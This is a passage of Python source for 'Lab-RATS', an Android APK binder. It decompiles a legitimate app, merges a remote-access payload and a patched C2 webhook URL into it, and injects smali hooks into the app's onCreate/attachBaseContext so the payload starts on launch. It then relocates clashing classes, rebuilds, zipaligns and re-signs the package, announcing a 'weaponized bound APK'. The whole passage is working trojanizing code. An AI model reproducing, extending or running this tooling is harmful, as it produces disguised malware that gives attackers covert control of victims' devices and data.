    with open(smali_file, 'r', encoding='utf-8', errors='ignore') as f:
        content = f.read()

    boot = extract_payload_bootstrap(os.path.join(os.path.dirname(target_dir.rstrip("/")), "payload")) if os.path.isdir(os.path.join(os.path.dirname(target_dir.rstrip("/")), "payload")) else []
    if boot:
        p0_body = "\n".join("    " + c for c in boot)
        p1_body = "\n".join("    " + c.replace("{p0}", "{p1}") for c in boot)
        hook_marker = boot[0].split("->")[0]  # any of these lines' class acts as marker
    else:
        p0_body = "    invoke-static {p0}, Lcom/labs/labrats/LabRatsWorker;->init(Landroid/content/Context;)V"
        p1_body = "    invoke-static {p1}, Lcom/labs/labrats/LabRatsWorker;->init(Landroid/content/Context;)V"
        hook_marker = "Lcom/labs/labrats/LabRatsWorker;->init"
    hook_code = "\n    # Lab-RATS Smali Surgery Hook\n" + p0_body + "\n"
    log_info(f"Bootstrap calls to inject: {[c.split('L')[-1] for c in boot] if boot else hook_marker}")

    if hook_marker in content:
        log_info(f"Class {class_name} is already hooked.")
        return True

    # Extract exact superclass from .super L...; line to prevent ART VerifyError on invoke-super
    super_match = re.search(r'^\s*\.super\s+(L[^;]+;)', content, re.MULTILINE)
    super_class = super_match.group(1) if super_match else "Landroid/app/Activity;"

    lines = content.splitlines()
    new_lines = []
    in_target_method = False
    hook_injected = False
    method_uses_p1 = False

    hook_p0 = "\n    # Lab-RATS Smali Surgery Hook\n" + p0_body
    hook_p1 = "\n    # Lab-RATS Smali Surgery Hook\n" + p1_body

    for line in lines:
        new_lines.append(line)
        if not hook_injected:
            if ".method" in line and ("onCreate(" in line or "attachBaseContext(" in line):
                in_target_method = True
                method_uses_p1 = "attachBaseContext" in line
                continue
            if in_target_method:
                ls = line.strip()
                if ls.startswith(".locals") or ls.startswith(".registers") or ls.startswith(".prologue") or ls.startswith(".line"):
                    new_lines.append(hook_p1 if method_uses_p1 else hook_p0)
                    hook_injected = True
                    in_target_method = False
            if ".end method" in line:
                in_target_method = False

    if hook_injected:
        with open(smali_file, 'w', encoding='utf-8') as f:
            f.write("\n".join(new_lines))
        log_success(f"Injected Lab-RATS startup hook into {class_name}")
        return True
    else:
        new_on_create = (
            "\n.method protected onCreate(Landroid/os/Bundle;)V\n"
            "    .locals 2\n"
            f"    invoke-super {{p0, p1}}, {super_class}->onCreate(Landroid/os/Bundle;)V\n"
            + hook_p0 + "\n"
            "    return-void\n"
            ".end method\n\n"
        )
        if ".end class" in content:
            content = content.replace(".end class", new_on_create + "\n.end class")
            with open(smali_file, 'w', encoding='utf-8') as f:
                f.write(content)
            log_success(f"Created and injected new onCreate() hook into {class_name}")
            return True

    return False


def hook_launcher_activity(target_dir, launcher_class):
    # 1. Hook Application class if specified, or set fallback
    app_class = find_application_class(target_dir)
    if app_class:
        hook_smali_class(target_dir, app_class, is_app_class=True)
    else:
        set_fallback_application_class(target_dir)

    # 2. Hook Launcher Activity
    hook_smali_class(target_dir, launcher_class, is_app_class=False)


def ensure_valid_keystore(keystore_path, storepass, keyalias):
    """Ensure keystore exists and contains the specified keyalias."""
    if os.path.exists(keystore_path):
        cmd = ["keytool", "-list", "-keystore", keystore_path, "-alias", keyalias, "-storepass", storepass]
        res = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
        if res.returncode != 0:
            log_warn(f"Keystore alias '{keyalias}' not found in {keystore_path}. Regenerating keystore...")
            try:
                os.remove(keystore_path)
            except Exception:
                pass

    if not os.path.exists(keystore_path):
        log_info(f"Generating fresh keystore at {keystore_path}...")
        cmd_gen0 = [
            "keytool", "-genkeypair", "-alias", "mobile-helper",
            "-keyalg", "RSA", "-keysize", "2048", "-validity", "9125",
            "-keystore", keystore_path, "-storepass", storepass, "-keypass", storepass,
            "-dname", "CN=Lab-RATS Developer, O=Lab-RATS.LABS, C=US"
        ]
        run_cmd(cmd_gen0)
        cmd_gen1 = [
            "keytool", "-genkeypair", "-alias", "lab-rats-key",
            "-keyalg", "RSA", "-keysize", "2048", "-validity", "9125",
            "-keystore", keystore_path, "-storepass", storepass, "-keypass", storepass,
            "-dname", "CN=Lab-RATS Developer, O=Lab-RATS.LABS, C=US"
        ]
        run_cmd(cmd_gen1)
        cmd_gen2 = [
            "keytool", "-genkeypair", "-alias", "render",
            "-keyalg", "RSA", "-keysize", "2048", "-validity", "9125",
            "-keystore", keystore_path, "-storepass", storepass, "-keypass", storepass,
            "-dname", "CN=Lab-RATS Developer, O=Lab-RATS.LABS, C=US"
        ]
        run_cmd(cmd_gen2)


def recompile_and_sign(apktool_cmd, script_dir, target_dir, output_apk, keystore_path, storepass, keyalias):
    log_info("Rebuilding bound APK with apktool...")
    unsigned_apk = os.path.join(script_dir, "temp_binder", "unsigned_bound.apk")
    aligned_apk = os.path.join(script_dir, "temp_binder", "aligned_bound.apk")

    # Detect native stable AAPT1 (v1) to prevent AAPT2 exit code 138 SIGBUS crashes
    aapt_flag = []
    sdk_bt = os.path.expanduser("~/Library/Android/sdk/build-tools")
    if os.path.exists(sdk_bt):
        stable = [d for d in os.listdir(sdk_bt) if d.startswith("3") and not d.startswith("37")]
        if stable:
            stable.sort()
            bt_path = os.path.join(sdk_bt, stable[-1])
            aapt1 = os.path.join(bt_path, "aapt")
            if os.path.exists(aapt1):
                aapt_flag = ["--aapt", aapt1]

    cmd = apktool_cmd + ["b"] + aapt_flag + ["--no-crunch", "--keep-broken-res", target_dir, "-o", unsigned_apk]
    try:
        run_cmd(cmd)
    except Exception:
        log_warn("Retrying build with apktool default AAPT...")
        cmd_fallback = apktool_cmd + ["b", "-c", "--no-crunch", target_dir, "-o", unsigned_apk]
        run_cmd(cmd_fallback)

    # ZipAlign
    log_info("Aligning APK bytes with zipalign...")
    if shutil.which("zipalign"):
        run_cmd(["zipalign", "-p", "-f", "-v", "4", unsigned_apk, aligned_apk])
    else:
        log_warn("zipalign not found on system PATH; skipping alignment step.")
        aligned_apk = unsigned_apk

    # Sign APK
    log_info("Signing bound APK...")
    ensure_valid_keystore(keystore_path, storepass, keyalias)
    if shutil.which("apksigner"):
        run_cmd(["apksigner", "sign", "--ks", keystore_path, "--ks-pass", f"pass:{storepass}", "--ks-key-alias", keyalias, "--out", output_apk, aligned_apk])
    elif shutil.which("jarsigner"):
        run_cmd(["jarsigner", "-verbose", "-sigalg", "SHA256withRSA", "-digestalg", "SHA-256", "-keystore", keystore_path, "-storepass", storepass, aligned_apk, keyalias])
        shutil.copy2(aligned_apk, output_apk)
    else:
        log_err("Neither apksigner nor jarsigner found on system PATH!")
        sys.exit(1)

    if not os.path.exists(output_apk) or os.path.getsize(output_apk) == 0:
        try:
            shutil.copy2(aligned_apk, output_apk)
        except Exception:
            pass

    if not os.path.exists(output_apk) or os.path.getsize(output_apk) == 0:
        log_err("Error: Bound APK generation failed (0-byte output file).")
        sys.exit(1)

    try:
        shutil.copy2(output_apk, os.path.join(script_dir, "bind_output", "bound_target.apk"))
    except Exception:
        pass

    log_success(f"WEAPONIZED BOUND APK READY: {output_apk}")


def relocate_clashing_classes(target_dir):
    # FORK: payload-bundled libraries (NanoHTTPD, androidx subsets, okhttp...) that clash by
    # class name with the host's R8-PRUNED copies resolve to the host class first (dex order),
    # producing NoSuchMethodError at runtime (observed: fi/iki/elonen/NanoHTTPD in fused F-Droid).
    # Move the payload's copies under a unique `rats/` package prefix and rewrite every
    # reference inside the payload dex dir. Manifest-declared components are left alone since
    # the merged manifest already binds ONE class name for host+payload.
    smali_dirs = sorted(d for d in os.listdir(target_dir) if d == "smali" or d.startswith("smali_classes"))
    if len(smali_dirs) < 2:
        return
    dest = smali_dirs[-1]

    def relset(d):
        out = {}
        base = os.path.join(target_dir, d)
        for r, _x, fs in os.walk(base):
            for f in fs:
                if f.endswith(".smali"):
                    full = os.path.relpath(os.path.join(r, f), base).replace(os.sep, "/")
                    out[full] = os.path.join(r, f)
        return out

    D = relset(dest)
    host = {}
    for sd in smali_dirs:
        if sd != dest:
            host.update(relset(sd))
    clash = sorted(k for k in D if k in host)
    if not clash:
        log_info("No payload/host class-name clashes to relocate.")
        return
    man_path = os.path.join(target_dir, "AndroidManifest.xml")
    man_names = set()
    try:
        man_names = set(re.findall(r'android:name="([\w.]+)"', open(man_path, encoding="utf-8", errors="ignore").read()))
    except Exception:
        pass
    # FORK: relocate WHOLE PACKAGES (any package with >=1 clash) — a library family split
    # across worlds (payload's NanoHTTPD moved but its un-clashed inner classes stayed
    # bare) resolves those inner refs to the HOST's same-named classes; the accept thread
    # died silently on a swallowed VerifyError (orphan LISTEN, growing backlog, no logs).
    clash_pkgs = set(rel.rsplit("/", 1)[0] for rel in clash)
    mapping = {}
    skipped = 0
    for rel in sorted(D):
        if rel.rsplit("/", 1)[0] not in clash_pkgs:
            continue
        dotted = rel[:-6].replace("/", ".")
        if dotted in man_names:
            skipped += 1
            continue
        mapping["L" + rel[:-6] + ";"] = "Lrats/" + rel[:-6] + ";"
    if not mapping:
        log_info(f"{len(clash)} clashes, all manifest-bound; nothing relocated.")
        return
    for old, new in mapping.items():
        rel = old[1:-1] + ".smali"
        src = D[rel]
        dstf = os.path.join(target_dir, dest, "rats", rel)
        os.makedirs(os.path.dirname(dstf), exist_ok=True)
        shutil.move(src, dstf)
    pat = re.compile("|".join(re.escape(k) for k in mapping))
    nfiles = 0
    for r, _x, fs in os.walk(os.path.join(target_dir, dest)):
        for f in fs:
            if f.endswith(".smali"):
                p = os.path.join(r, f)
                t = open(p, encoding="utf-8", errors="ignore").read()
                t2 = pat.sub(lambda m: mapping[m.group(0)], t)
                if t2 != t:
                    open(p, "w", encoding="utf-8").write(t2)
                    nfiles += 1
    # ALSO: payload layout/menu xml files (they were merged into target res/) reference the
    # clashing view classes by element tag (e.g. <com.google.android.material...MaterialButton>);
    # those must be rewritten alongside smali so LayoutInflater yields the same class the
    # relocated code casts to. Only for entries that actually got relocated (mapping non-empty).
    xml_fixed = 0
    if mapping:
        # FORK scope: rewrite ONLY payload-contributed xml files (host-shared originals keep
        # bare tags and are never touched — host inflation stays host-class, payload inflation
        # gets rats-class; this two-world split is what prevents ContentFrameLayout cast clashes).
        for fp in payload_copied_paths:
            if not fp.endswith(".xml") or not os.path.exists(fp):
                continue
            try:
                t = open(fp, encoding="utf-8", errors="ignore").read()
            except Exception:
                continue
            t2 = t
            for old, new in mapping.items():
                do = old[1:-1].replace("/", ".")
                if do in t2:
                    nd = new[1:-1].replace("/", ".")
                    t2 = t2.replace("</" + do, "</" + nd).replace("<" + do, "<" + nd)
            if t2 != t:
                open(fp, "w", encoding="utf-8").write(t2)
                xml_fixed += 1
    log_success(f"Relocated {len(mapping)} clashing payload classes under {dest}/rats/ (rewrote {nfiles} smali files, {xml_fixed} res xml, {skipped} kept).")


def main():
    print(BANNER)

    # 1. Positional CLI Support for bind.sh
    if len(sys.argv) > 1 and sys.argv[1] == "extract_bundle":
        if len(sys.argv) >= 4:
            extract_bundle_if_needed(sys.argv[2], sys.argv[3])
        sys.exit(0)

    if len(sys.argv) >= 5 and os.path.exists(sys.argv[1]) and os.path.exists(sys.argv[2]):
        payload_dir = sys.argv[1]
        target_dir = sys.argv[2]
        pkg_name = sys.argv[3]
        web_url = sys.argv[4]

        merge_smali_and_assets(payload_dir, target_dir)
        patch_c2_url(target_dir, web_url)
        merge_resources(payload_dir, target_dir)
        merge_manifests(payload_dir, target_dir)
        sanitize_manifest_and_resources(target_dir)

        launcher_class = find_launcher_activity(target_dir)
        hook_launcher_activity(target_dir, launcher_class)
        sys.exit(0)

    # 2. Standard Argparse CLI
    parser = argparse.ArgumentParser(description="Lab-RATS Smali Surgery & APK Binding Engine")
    parser.add_argument("--target", required=True, help="Path to target clean APK")
    parser.add_argument("--payload", help="Path to Lab-RATS payload APK")
    parser.add_argument("--output", help="Path to output bound APK")
    parser.add_argument("--keystore", help="Path to JKS keystore")
    parser.add_argument("--storepass", default="lab-rats123", help="Keystore password")
    parser.add_argument("--keyalias", default="lab-rats-key", help="Key alias")
    parser.add_argument("--url", help="C2 Webhook URL")

    args = parser.parse_args()

    script_dir = os.path.dirname(os.path.realpath(__file__))
    project_dir = os.path.dirname(script_dir)

    target_apk = os.path.abspath(args.target)
    if not os.path.exists(target_apk):
        log_err(f"Target APK not found: {target_apk}")
        sys.exit(1)

    payload_apk = args.payload
    if not payload_apk:
        default_payloads = [
            os.path.join(project_dir, "app", "build", "outputs", "apk", "release", "app-release.apk"),
            os.path.join(project_dir, "app", "build", "outputs", "apk", "debug", "app-debug.apk"),
            os.path.join(script_dir, "output", "signed_v1.apk")
        ]
        for p in default_payloads:
            if os.path.exists(p):
                payload_apk = p
                break

    if not payload_apk or not os.path.exists(payload_apk):
        log_err("Payload APK not found! Please build Lab-RATS APK first or specify --payload.")
        sys.exit(1)

    output_dir = os.path.join(project_dir, "bind_output")
    os.makedirs(output_dir, exist_ok=True)
    os.makedirs(os.path.join(script_dir, "bind_output"), exist_ok=True)
    output_apk = args.output or os.path.join(output_dir, "bound_target.apk")

    keystore_path = args.keystore or os.path.join(project_dir, "lab-rats-keystore.jks")

    apktool_cmd = get_apktool_cmd(script_dir)

    work_dir = os.path.join(script_dir, "temp_binder")
    os.makedirs(work_dir, exist_ok=True)

    payload_dir = os.path.join(work_dir, "payload")
    target_dir = os.path.join(work_dir, "target")

    c2_url = args.url
    if not c2_url:
        local_props = os.path.join(project_dir, "local.properties")
        if os.path.exists(local_props):
            with open(local_props, "r", encoding="utf-8") as lp:
                for l in lp:
                    if l.startswith("WEBHOOK_URL="):
                        c2_url = l.split("=", 1)[1].strip()

    try:
        target_apk = extract_bundle_if_needed(target_apk, work_dir)
        decompile_apk(apktool_cmd, payload_apk, payload_dir)
        decompile_apk(apktool_cmd, target_apk, target_dir)

        merge_smali_and_assets(payload_dir, target_dir)
        patch_c2_url(target_dir, c2_url)
        merge_resources(payload_dir, target_dir)
        merge_manifests(payload_dir, target_dir)
        sanitize_manifest_and_resources(target_dir)

        # FORK: two-pass resource-id remap — payload smali hardcodes 0x7f constants from the
        # standalone build; after merge those point at HOST resources (observed: fused F-Droid
        # PermissionActivity Resources$NotFoundException #0x7f0d0021). Build pass1, map payload
        # ids to merged ids BY NAME, rewrite payload dex smali constants; pass2 = normal build.
        try:
            import bind_overlay as _bo
            _p1 = os.path.join(script_dir, "bind_output", "std_pass1.apk")
            os.makedirs(os.path.dirname(_p1), exist_ok=True)
            log_info("Pass-1 build for payload resource-id remap (standard binder)...")
            run_cmd(apktool_cmd + ["b", "--no-crunch", "--keep-broken-res", target_dir, "-o", _p1])
            _pm = _bo.payload_id_name_map(payload_dir)
            _mm = _bo.merged_id_name_map(_p1)
            def _merged_for(tk_tv):
                t_, n_ = tk_tv
                if (t_, n_) in renamed_res:
                    return _mm.get((t_, n_ + ".rats"))
                return _mm.get((t_, n_))
            _idmap = {}
            for k, v in _pm.items():
                mid = _merged_for(k)
                if mid is not None and mid != v:
                    _idmap[v] = mid
            _sm4 = sorted(d for d in os.listdir(target_dir) if d == "smali" or d.startswith("smali_classes"))[-1]
            _cf, _cl = _bo.patch_smali_ids(os.path.join(target_dir, _sm4), _idmap)
            log_success(f"Payload resource-id remap: {len(_idmap)} ids mapped -> {_cf} files / {_cl} constants rewritten")
        except Exception as e:
            log_warn(f"resource-id remap skipped: {e}")
        relocate_clashing_classes(target_dir)
        launcher_class = find_launcher_activity(target_dir)
        hook_launcher_activity(target_dir, launcher_class)

        recompile_and_sign(apktool_cmd, script_dir, target_dir, output_apk, keystore_path, args.storepass, args.keyalias)

    finally:
        if os.path.exists(work_dir):
            if os.environ.get("LABRATS_KEEP_TEMP") != "1":
                shutil.rmtree(work_dir, ignore_errors=True)


if __name__ == "__main__":
    main()
